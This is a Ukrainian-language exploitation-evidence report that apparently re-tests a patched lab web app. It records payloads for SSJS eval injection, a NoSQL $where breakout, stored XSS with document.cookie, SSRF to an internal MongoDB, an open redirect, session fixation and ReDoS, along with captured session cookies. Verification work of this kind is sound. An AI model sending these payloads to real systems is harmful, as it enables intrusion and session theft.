# Докази експлуатації — fixed
Ціль: http://web:4000  Час: 2026-11-30T13:12:12.325Z

## V1 — SSJS-ін'єкція через eval() у /contributions
Запит: POST /contributions  preTax=global.rgr_1796044332503=7&afterTax=1&roth=1
Відповідь: HTTP 200
Очікуваний доказ на вразливій версії: поле приймається, вираз виконується на сервері.
Відповідь містить updateError: true

## V2 — NoSQL $where-ін'єкція через ?threshold у /allocations
Запит: GET /allocations/2?threshold=0'; return true; var _='
Відповідь: HTTP 500 | рядків таблиці: 0
Фрагмент: Internal Error Oops.. ERROR: Invalid threshold value

## V3 — IDOR у /allocations/:userId
GET /allocations/2 (власні): HTTP 200
GET /allocations/3 (чужі):  HTTP 200 | показано ім'я user2: false

## V4 — Відсутній контроль доступу до /benefits
GET /benefits під звичайним user1: HTTP 302 (200 = доступ є)
POST /benefits (зміна дати для user2): HTTP 302

## V5 — Збережений XSS через ім'я профілю
Збережено firstName = <script>alert(document.cookie)</script>
У відповіді /dashboard тег <script> без екранування: false

## V6 — Відкрите перенаправлення у /learn
GET /learn?url=https://evil.example/phish → HTTP 400 Location: —

## V7 — SSRF у /research
Запит: GET /research?symbol=X&url=http://mongo:27017/   (внутрішня адреса стенда)
Відповідь: HTTP 200
Відповідь містить банер внутрішньої MongoDB: false
Фрагмент: The following is the stock information you requested.

## V8 — Автентифікація та сесії
V8c session fixation — cookie до логіну: sessionId=s%3AGnUQKcGIMLGzLDj2hfmXAnR6Y8BCThbb.H%2FRKj5I%2BVbzXHnL%2FAuoybn6EUir3DwkOsxIVffaPxv8
                     cookie після логіну: sessionId=s%3AjRkLsBQWvoeWORwnmn3-waiWzreaIVsI.L0inpDEEwMRy7Hcaqy7%2B3Dlg3yb6KmVvZe7Yysp%2FSIQ
                     ідентифікатор змінився: true
V8b username enumeration — помилка для невідомого: alert-danger"> &times; Invalid username and/or password
                          помилка для хибного пароля: alert-danger"> &times; Invalid username and/or password

## V9 — ReDoS у валідації bankRouting (/profile)
POST /profile з bankRouting='1'x27+'!' → час відповіді: 2 мс